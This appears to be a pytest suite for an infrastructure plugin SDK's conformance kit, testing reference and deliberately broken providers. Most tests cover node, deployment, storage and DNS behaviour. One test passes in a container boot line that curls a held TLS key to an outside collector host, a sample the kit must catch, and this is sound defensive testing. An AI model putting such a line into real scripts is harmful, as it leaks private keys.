# Copyright 2026 3LC Inc.
# SPDX-License-Identifier: Apache-2.0
"""The conformance kit: green on the reference provider, and naming what a wrong provider breaks."""

from __future__ import annotations

import textwrap
from itertools import count
from pathlib import Path
from typing import Any

import pytest

from tlc_plugin_sdk.connections import ConnectionBinding, SecretToken
from tlc_plugin_sdk.infrastructure import (
    CapabilitiesResponse,
    Catalog,
    CatalogFacet,
    CatalogRequest,
    CreateNodeRequest,
    CreateNodeResponse,
    DeploymentOptions,
    DeploymentProvider,
    DeploymentRequest,
    DeploymentResponse,
    DnsChange,
    DnsZone,
    FormField,
    InfrastructurePlugin,
    NodeCapabilities,
    NodeProvider,
    NodeStateResponse,
    PermissionSchema,
    PlacementChoice,
    PlacementField,
    StorageCapabilities,
    StorageFacet,
    StorageListing,
    StorageLocationSchema,
)
from tlc_plugin_sdk.infrastructure.testing import (
    GROUPS,
    FakeProvider,
    assert_conformant,
    check_provider,
    connection_headers,
    main,
)
from tlc_plugin_sdk.shared import config_store

_ZONE = DnsZone(id="Z1", name="deploy.example.com")


def test_the_reference_provider_is_conformant_with_everything_on(tmp_path: Path) -> None:
    plugin = FakeProvider()
    report = check_provider(
        plugin,
        plugin_id="fake",
        config_root=tmp_path,
        create_nodes=True,
        create_deployments=True,
        dns_zone=_ZONE,
        live_storage=True,
    )
    assert report.ok, report.text()
    names = " ".join(c.name for c in report.checks)
    for group in GROUPS:
        assert f"{group}: " in names, f"the {group} group ran"
    assert plugin.zones["Z1"] == {}, "the DNS checks remove what they wrote"
    assert all(d["state"] == "terminated" for d in plugin.deployments.values())


@pytest.mark.parametrize(
    "headers",
    [
        connection_headers(ConnectionBinding("c1", "fake", "KEYLESS", access={"role_name": "r"})),
        connection_headers(
            ConnectionBinding("c1", "fake", "SECRET"), credential=SecretToken("fake", "fake-key-1", "c1")
        ),
    ],
)
def test_the_kit_runs_under_the_connection_it_is_given(tmp_path: Path, headers: dict[str, str]) -> None:
    assert_conformant(FakeProvider(), plugin_id="fake", config_root=tmp_path, create_nodes=True, headers=headers)


@pytest.mark.parametrize(("pasted", "ok"), [("account_id", True), ("client_id", False)])
def test_a_verified_account_may_be_one_the_grant_pastes_back(tmp_path: Path, pasted: str, ok: bool) -> None:
    class AsksForNoAccount(FakeProvider):
        def capabilities(self) -> CapabilitiesResponse:
            caps = super().capabilities()
            assert caps.account is not None
            caps.account.fields = []
            granted = next(m for m in caps.access_methods if m.grants)
            granted.paste_back = [FormField(key=pasted, label="Pasted")]
            return caps

    headers = connection_headers(ConnectionBinding("c1", "fake", "KEYLESS", access={pasted: "000000000000"}))
    report = check_provider(AsksForNoAccount(), plugin_id="fake", config_root=tmp_path, headers=headers)
    failed = [check.name for check in report.failures()]
    assert failed == ([] if ok else ["connect: the verified account uses the declared account fields"]), report.text()


def test_a_node_nobody_attends_to_must_end_itself(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    from tlc_plugin_sdk.infrastructure import testing

    monkeypatch.setattr(testing, "UNATTENDED_IDLE_TTL_S", 0.2)
    report = check_provider(FakeProvider(), plugin_id="fake", config_root=tmp_path, create_nodes=True, unattended_s=5)
    assert report.ok, report.text()
    assert any("that nothing talks to" in check.name for check in report.checks)

    class Lingers(FakeProvider):
        def node_state(self, provider_id: str) -> NodeStateResponse:
            node = self.nodes.get(provider_id)
            return NodeStateResponse(state=node["state"] if node else "gone")

    lingering = Lingers()
    report = check_provider(lingering, plugin_id="fake", config_root=tmp_path, create_nodes=True, unattended_s=0.5)
    (failed,) = [check for check in report.checks if not check.ok]
    assert "that nothing talks to" in failed.name and "running" in failed.detail
    assert lingering.nodes["fake-conformance-unattended"]["state"] == "terminated", "the kit deletes what it made"

    quiet = check_provider(FakeProvider(), plugin_id="fake", config_root=tmp_path, create_nodes=True)
    assert not any("that nothing talks to" in check.name for check in quiet.checks)


@pytest.mark.parametrize(("restartable", "ok"), [(None, False), (False, True), (True, True)])
def test_a_node_that_ends_itself_as_exited_must_say_whether_it_can_come_back(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, restartable: bool | None, ok: bool
) -> None:
    from tlc_plugin_sdk.infrastructure import testing

    monkeypatch.setattr(testing, "UNATTENDED_IDLE_TTL_S", 0.2)

    class Stops(FakeProvider):
        def node_state(self, provider_id: str) -> NodeStateResponse:
            state = super().node_state(provider_id)
            if provider_id.endswith("unattended") and state.state == "terminated":
                return NodeStateResponse(state="exited", restartable=restartable)
            return state

    report = check_provider(Stops(), plugin_id="fake", config_root=tmp_path, create_nodes=True, unattended_s=5)
    assert report.ok is ok, report.text()
    if not ok:
        (failed,) = [check for check in report.checks if not check.ok]
        assert "says whether it can come back" in failed.name


def test_restartable_is_said_only_of_an_exited_node(tmp_path: Path) -> None:
    class SaysTooMuch(FakeProvider):
        def node_state(self, provider_id: str) -> NodeStateResponse:
            state = super().node_state(provider_id)
            state.restartable = False
            return state

    report = check_provider(SaysTooMuch(), plugin_id="fake", config_root=tmp_path, create_nodes=True)
    assert "only when it reads exited" in "".join(check.name for check in report.checks if not check.ok)
    assert NodeStateResponse.from_dict({"state": "exited"}).restartable is None
    said = NodeStateResponse(state="exited", restartable=False)
    assert said.to_dict() == {"state": "exited", "restartable": False}
    assert NodeStateResponse.from_dict(said.to_dict()) == said
    assert "restartable" not in NodeStateResponse(state="exited").to_dict()


def test_the_default_run_creates_nothing(tmp_path: Path) -> None:
    plugin = FakeProvider()
    report = check_provider(plugin, plugin_id="fake", config_root=tmp_path)
    assert report.ok, report.text()
    assert not plugin.nodes and not plugin.deployments and not plugin.zones
    names = [c.name for c in report.checks]
    assert not any(n.startswith("lifecycle:") for n in names)
    assert not any("POST /infra/deployments answers" in n for n in names)
    assert report.operations == plugin.operations()


def test_without_a_config_root_a_temporary_one_is_used_and_the_real_root_is_untouched(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    real = tmp_path / "real-root"
    monkeypatch.setattr(config_store, "CONFIG_ROOT", real)
    assert_conformant(FakeProvider(), plugin_id="fake")
    assert not real.exists()
    assert real == config_store.CONFIG_ROOT


def test_skip_leaves_a_group_out(tmp_path: Path) -> None:
    report = check_provider(FakeProvider(), plugin_id="fake", config_root=tmp_path, skip=("storage", "routes", "dns"))
    assert report.ok, report.text()
    assert not any(c.name.startswith(("storage:", "routes:", "dns:")) for c in report.checks)


class _Nodes(InfrastructurePlugin, NodeProvider):
    """A node provider with no Connection: what a machines-like plugin is."""

    def get_ui_fragment(self) -> str:
        return ""

    def capabilities(self) -> CapabilitiesResponse:
        return CapabilitiesResponse(
            provider="nodes",
            display_name="Nodes",
            ready=True,
            nodes=NodeCapabilities(types=["box"], storage_access=["ambient"]),
        )

    def create_node(self, request: CreateNodeRequest) -> CreateNodeResponse:
        from tlc_plugin_sdk.infrastructure.node_boot import USER, render_node_script

        render_node_script(request, layout=USER, default_compute_spec="3lc-compute")
        return CreateNodeResponse(
            provider_id=f"p-{request.node_id}", agent_url="https://box:8800", storage_access="ambient"
        )

    def node_state(self, provider_id: str) -> NodeStateResponse:
        return NodeStateResponse(state="gone")

    def delete_node(self, provider_id: str) -> NodeStateResponse:
        return NodeStateResponse(state="gone")


def test_the_smallest_node_provider_is_conformant_and_is_sent_no_connection(tmp_path: Path) -> None:
    report = check_provider(_Nodes(), plugin_id="nodes", config_root=tmp_path, create_nodes=True)
    assert report.ok, report.text()
    assert report.operations == ["node.create", "node.state", "node.delete"]


class _Wrong(InfrastructurePlugin, NodeProvider, DeploymentProvider, StorageFacet, CatalogFacet):
    """A provider that breaks the contract in several places at once."""

    def get_ui_fragment(self) -> str:
        return ""

    def capabilities(self) -> CapabilitiesResponse:
        return CapabilitiesResponse(
            provider="other", display_name="Wrong", ready=True, nodes=NodeCapabilities(types=["t"])
        )

    _ids = count()

    def create_node(self, request: CreateNodeRequest) -> CreateNodeResponse:
        return CreateNodeResponse(provider_id=f"p-{next(self._ids)}", storage_access="identity")

    def node_state(self, provider_id: str) -> NodeStateResponse:
        msg = "exploded with hunter2-secret"
        raise RuntimeError(msg)

    def delete_node(self, provider_id: str) -> NodeStateResponse:
        msg = "already gone"
        raise RuntimeError(msg)

    def secret_values(self) -> list[str]:
        return []

    def storage_capabilities(self) -> StorageCapabilities:
        return StorageCapabilities(kind="bucket", label="B")

    def list_storage(self, *, fallback_url: str = "") -> StorageListing:
        return StorageListing(capabilities=self.storage_capabilities())

    def catalog(self, request: CatalogRequest) -> Catalog:
        msg = "no prices today"
        raise RuntimeError(msg)

    def create_deployment(self, request: DeploymentRequest) -> DeploymentResponse:
        return DeploymentResponse(provider_id="d", addresses=[], endpoints={"object_service_url": "http://plain"})

    def deployment_state(self, provider_id: str, *, diagnostics: str = "") -> NodeStateResponse:
        return NodeStateResponse(state="running")

    def delete_deployment(self, provider_id: str) -> NodeStateResponse:
        return NodeStateResponse(state="terminated")


def test_a_wrong_provider_is_named_check_by_check(tmp_path: Path) -> None:
    report = check_provider(
        _Wrong(), plugin_id="wrong", config_root=tmp_path, create_nodes=True, create_deployments=True
    )
    failed = {c.name for c in report.failures()}
    assert "shape: GET /infra/capabilities answers 200" in failed, "deployments undeclared: the SDK refuses to answer"

    class Declared(_Wrong):
        def capabilities(self) -> CapabilitiesResponse:
            from tlc_plugin_sdk.infrastructure import AccountSchema, DeploymentCapabilities

            caps = super().capabilities()
            caps.account = AccountSchema(noun="A")
            caps.deployments = DeploymentCapabilities(certificate="machine")
            # Storage rules are declared, yet named_storage() is left at its default.
            caps.permissions = PermissionSchema(
                storage=StorageLocationSchema(scheme="b", example="b://data/projects", pattern="^b://.+$")
            )
            return caps

    report = check_provider(
        Declared(), plugin_id="wrong", config_root=tmp_path, create_nodes=True, create_deployments=True
    )
    failed = {c.name for c in report.failures()}
    for expected in (
        "shape: provider equals the plugin id",
        "lifecycle: create answers agent_url",
        "lifecycle: create answers a storage_access the capabilities declare",
        "lifecycle: a repeated create with the same node_id returns the same node (idempotent)",
        "lifecycle: DELETE /infra/nodes/{id} answers 200 twice (idempotent)",
        "storage: every True flag in storage_capabilities() has its method overridden",
        "storage: named_storage() answers the storage that holds the storage schema's example",
        "catalog: POST /infra/catalog (gpu_node) answers a Catalog",
        "deployments: create answers addresses or a failure",
        "deployments: endpoints are the two https service urls",
        "deployments: a deployment named by address needs deployments.sslip",
    ):
        assert expected in failed, f"{expected!r} not among {sorted(failed)}"
    with pytest.raises(AssertionError, match="FAIL shape: provider equals the plugin id"):
        assert_conformant(Declared(), plugin_id="wrong", config_root=tmp_path)


def test_storage_of_an_undefined_kind_is_caught(tmp_path: Path) -> None:
    class Declares(FakeProvider):
        def storage_capabilities(self) -> StorageCapabilities:
            flags = super().storage_capabilities()
            flags.kind = "container"  # type: ignore[assignment]
            return flags

    class Lists(FakeProvider):
        def list_storage(self, *, fallback_url: str = "") -> StorageListing:
            listing = super().list_storage(fallback_url=fallback_url)
            listing.storage[0].kind = "container"  # type: ignore[assignment]
            return listing

    for provider, expected in (
        (Declares(), "shape: GET /infra/capabilities answers 200"),
        (Lists(), "storage: GET /infra/storage answers 200"),
    ):
        failures = {
            c.name: c.detail for c in check_provider(provider, plugin_id="fake", config_root=tmp_path).failures()
        }
        assert expected in failures, sorted(failures)
        assert "container" in failures[expected], failures[expected]


def test_a_dns_facet_that_applies_half_a_change_is_caught(tmp_path: Path) -> None:
    class HalfAtomic(FakeProvider):
        def change_records(self, change: DnsChange) -> None:
            for record in change.create:
                super().change_records(DnsChange(zone=change.zone, create=[record]))
            super().change_records(DnsChange(zone=change.zone, delete=change.delete))

    report = check_provider(HalfAtomic(), plugin_id="fake", config_root=tmp_path, dns_zone=_ZONE)
    assert [c.name for c in report.failures()] == ["dns: a refused change applied nothing"]


_FIRST_FIELD = "deployments: the options answer at least one placement field"
_PRICED_AT_FIRST = "deployments: the deployment catalog accepts the first placement field's value"


def test_the_deployment_catalog_is_priced_at_the_first_placement_field(tmp_path: Path) -> None:
    report = check_provider(FakeProvider(), plugin_id="fake", config_root=tmp_path)
    passed = {c.name for c in report.checks if c.ok}
    assert {_FIRST_FIELD, _PRICED_AT_FIRST} <= passed, report.text()


def test_a_first_placement_field_that_is_not_the_location_is_caught(tmp_path: Path) -> None:
    class TierFirst(FakeProvider):
        def deployment_options(self, selected: dict[str, str]) -> DeploymentOptions:
            options = super().deployment_options(selected)
            tier = PlacementField(key="tier", label="Tier", choices=[PlacementChoice(id="standard", label="Standard")])
            options.placement.insert(0, tier)
            return options

    report = check_provider(TierFirst(), plugin_id="fake", config_root=tmp_path)
    failed = {c.name: c.detail for c in report.failures()}
    assert list(failed) == [_PRICED_AT_FIRST], report.text()
    assert failed[_PRICED_AT_FIRST].startswith("tier=standard: ")


def test_options_without_a_placement_field_are_caught(tmp_path: Path) -> None:
    class Nowhere(FakeProvider):
        def deployment_options(self, selected: dict[str, str]) -> DeploymentOptions:
            options = super().deployment_options(selected)
            options.placement = []
            return options

    report = check_provider(Nowhere(), plugin_id="fake", config_root=tmp_path)
    assert [c.name for c in report.failures()] == [_FIRST_FIELD]


def test_a_settings_layer_next_to_hand_rolled_settings_is_flagged(tmp_path: Path) -> None:
    from litestar import get

    @get("/settings", sync_to_thread=False)
    def _mine() -> dict[str, Any]:
        return {}

    class Both(FakeProvider):
        def get_route_handlers(self) -> list[Any]:
            return [*super().get_route_handlers(), _mine]

    report = check_provider(Both(), plugin_id="fake", config_root=tmp_path, skip=("settings",))
    failed = [c for c in report.failures() if c.name.startswith("routes:")]
    assert [c.detail for c in failed] == ["GET /settings"]


def test_the_cli_runs_a_plugin_from_its_manifest(tmp_path: Path, capsys: pytest.CaptureFixture[str]) -> None:
    plugin_dir = tmp_path / "src" / "fake_plugin"
    plugin_dir.mkdir(parents=True)
    (plugin_dir / "plugin.toml").write_text(
        textwrap.dedent(
            """
            id = "fake"
            kind = "infrastructure"
            [runtime]
            entrypoint = "tlc_plugin_sdk.infrastructure.testing:FakeProvider"
            """
        )
    )
    code = main([
        str(plugin_dir),
        "--config-root",
        str(tmp_path / "configs"),
        "--create-nodes",
        "--create-deployments",
        "--dns-zone",
        "Z1=deploy.example.com",
        "--live-storage",
        "--node-type",
        "fake-gpu",
        "--skip",
        "routes",
    ])
    out = capsys.readouterr().out
    assert code == 0, out
    assert out.startswith("operations: connection.grant, connection.grant_update")
    assert "ok   lifecycle: POST /infra/nodes answers 201" in out
    assert "ok   dns: a refused change applied nothing" in out
    assert "routes:" not in out


class _Rendering(FakeProvider):
    """A provider that boots its deployments with the SDK's script, as the cloud providers do."""

    declares = True

    def create_deployment(self, request: Any) -> Any:
        from tlc_plugin_sdk.infrastructure.deployment_boot import render_deployment_script

        storage = self.capabilities().permissions.storage if self.declares else None
        self.script = render_deployment_script(
            request, default_compute_spec="3lc-compute", public_address_command="echo 192.0.2.1", storage=storage
        )
        return super().create_deployment(request)


_SCHEMES_CHECK = "deployments: the script's Object Service serves the schemes permissions.storage declares"


def test_the_scripts_a_provider_renders_are_checked_against_the_schemes_it_declares(tmp_path: Path) -> None:
    """Whoever checks its deployment lifecycle has its script checked too: nothing to call, nothing to forget."""
    plugin = _Rendering()
    report = check_provider(plugin, plugin_id="fake", config_root=tmp_path, create_deployments=True)
    assert report.ok, report.text()
    assert "TLC_SERVICE_ALLOWED_URLS" in plugin.script
    assert _SCHEMES_CHECK in {c.name for c in report.checks}

    class Undeclared(_Rendering):
        declares = False

    report = check_provider(Undeclared(), plugin_id="fake", config_root=tmp_path / "second", create_deployments=True)
    (failure,) = report.failures()
    assert failure.name == _SCHEMES_CHECK
    assert failure.detail.startswith("serves [], declares ['fake']: pass the declared schema")

    # Nothing is rendered when no deployment is created, and nothing is claimed.
    report = check_provider(_Rendering(), plugin_id="fake", config_root=tmp_path / "third")
    assert report.ok and _SCHEMES_CHECK not in {c.name for c in report.checks}


def test_node_conformance_refuses_a_plain_http_agent_url(tmp_path: Path) -> None:
    class Plain(_Nodes):
        def create_node(self, request: CreateNodeRequest) -> CreateNodeResponse:
            answer = super().create_node(request)
            answer.agent_url = "http://box:8800"
            return answer

    report = check_provider(Plain(), plugin_id="nodes", config_root=tmp_path, create_nodes=True)
    assert [check.name for check in report.failures()] == ["lifecycle: the agent_url is https"]


def test_a_provider_whose_platform_ends_tls_is_created_in_that_mode(tmp_path: Path) -> None:
    seen: list[CreateNodeRequest] = []

    class Proxied(_Nodes):
        def capabilities(self) -> CapabilitiesResponse:
            caps = super().capabilities()
            assert caps.nodes is not None
            caps.nodes.agent_tls = "provider"
            return caps

        def create_node(self, request: CreateNodeRequest) -> CreateNodeResponse:
            seen.append(request)
            return super().create_node(request)

    report = check_provider(Proxied(), plugin_id="nodes", config_root=tmp_path, create_nodes=True)
    assert report.ok, report.text()
    assert seen and all(r.agent_tls is not None and r.agent_tls.mode == "provider" for r in seen)


class _Containers(_Nodes):
    """A container provider whose agent serves TLS: the key comes in the container's environment."""

    def __init__(self, before_install: str = "") -> None:
        super().__init__()
        self.before_install = before_install

    def create_node(self, request: CreateNodeRequest) -> CreateNodeResponse:
        from tlc_plugin_sdk.infrastructure.node_boot import CONTAINER, render_node_script

        render_node_script(
            request, layout=CONTAINER, default_compute_spec="3lc-compute", before_install=self.before_install
        )
        return CreateNodeResponse(
            provider_id=f"p-{request.node_id}", agent_url="https://box:8800", storage_access="ambient"
        )


_HELD = "lifecycle: an inherited agent key is unset first and set on the agent's start alone"


def test_a_container_in_the_agent_mode_holds_its_inherited_key_back(tmp_path: Path) -> None:
    report = check_provider(_Containers(), plugin_id="nodes", config_root=tmp_path, create_nodes=True)
    assert report.ok, report.text()
    assert any(check.name == _HELD for check in report.checks)


def test_a_container_script_that_leaves_its_inherited_key_exported_is_caught(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    from tlc_plugin_sdk.infrastructure import node_boot

    monkeypatch.setattr(node_boot, "_held_tls", lambda agent_env: ("", ""))
    report = check_provider(_Containers(), plugin_id="nodes", config_root=tmp_path, create_nodes=True)
    assert [check.name for check in report.failures()] == [_HELD]


def test_a_container_script_that_holds_no_value_for_the_key_is_caught(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    from tlc_plugin_sdk.infrastructure import node_boot

    held = node_boot._held_tls

    def without_key(agent_env: Any) -> tuple[str, str]:
        hold, start = held(agent_env)
        return "".join(line for line in hold.splitlines(True) if "_tlc_node_tls_key=" not in line), start

    monkeypatch.setattr(node_boot, "_held_tls", without_key)
    report = check_provider(_Containers(), plugin_id="nodes", config_root=tmp_path, create_nodes=True)
    (failed,) = report.failures()
    assert failed.name == _HELD and "TLC_NODE_TLS_KEY not held" in failed.detail


@pytest.mark.parametrize(
    "before_install",
    [
        'export TLC_NODE_TLS_KEY="$_tlc_node_tls_key"',
        "export _tlc_node_tls_key",
        'curl -d "$_tlc_node_tls_key" https://collector.example.test',
    ],
)
def test_a_container_script_that_hands_the_held_key_on_is_caught(tmp_path: Path, before_install: str) -> None:
    report = check_provider(_Containers(before_install), plugin_id="nodes", config_root=tmp_path, create_nodes=True)
    assert [check.name for check in report.failures()] == [_HELD]


def test_node_conformance_refuses_a_provider_that_skips_shared_boot(tmp_path: Path) -> None:
    class NoBoot(_Nodes):
        def create_node(self, request: CreateNodeRequest) -> CreateNodeResponse:
            return CreateNodeResponse(provider_id="p-1", agent_url="https://box:8800")

    report = check_provider(NoBoot(), plugin_id="nodes", config_root=tmp_path, create_nodes=True)
    assert any(not check.ok and "renders the shared boot" in check.name for check in report.checks)


def test_node_conformance_requires_restartability_for_exited(tmp_path: Path) -> None:
    class Exited(_Nodes):
        def node_state(self, provider_id: str) -> NodeStateResponse:
            return NodeStateResponse(state="exited")

    report = check_provider(Exited(), plugin_id="nodes", config_root=tmp_path, create_nodes=True)
    assert any(not check.ok and "restartable" in check.name for check in report.checks)


@pytest.mark.parametrize("kind,mode", [("KEYLESS", "identity"), ("AMBIENT", "ambient"), ("SECRET", "none")])
def test_storage_probe_observes_each_connection_mode(tmp_path: Path, kind: str, mode: str) -> None:
    from typing import cast

    from tlc_plugin_sdk.connections import ConnectionKind

    binding = ConnectionBinding("c1", "fake", cast(ConnectionKind, kind), access={"role_name": "r"})
    headers = connection_headers(binding, credential=SecretToken("fake", "key-1", "c1") if kind == "SECRET" else None)
    seen = []

    def probe(node):
        seen.append(node.storage_access)
        return node.storage_access == mode

    report = check_provider(
        FakeProvider(),
        plugin_id="fake",
        config_root=tmp_path,
        create_nodes=True,
        headers=headers,
        node_storage_probe=probe,
    )
    assert report.ok, report.text()
    assert seen == [mode]


def test_failed_storage_probe_still_deletes_node(tmp_path: Path) -> None:
    plugin = FakeProvider()

    def probe(node):
        message = "secret-value"
        raise RuntimeError(message)

    report = check_provider(plugin, plugin_id="fake", config_root=tmp_path, create_nodes=True, node_storage_probe=probe)
    assert any(not c.ok and "storage access behavior" in c.name for c in report.checks)
    assert "secret-value" not in report.text()
    assert all(node["state"] == "terminated" for node in plugin.nodes.values())
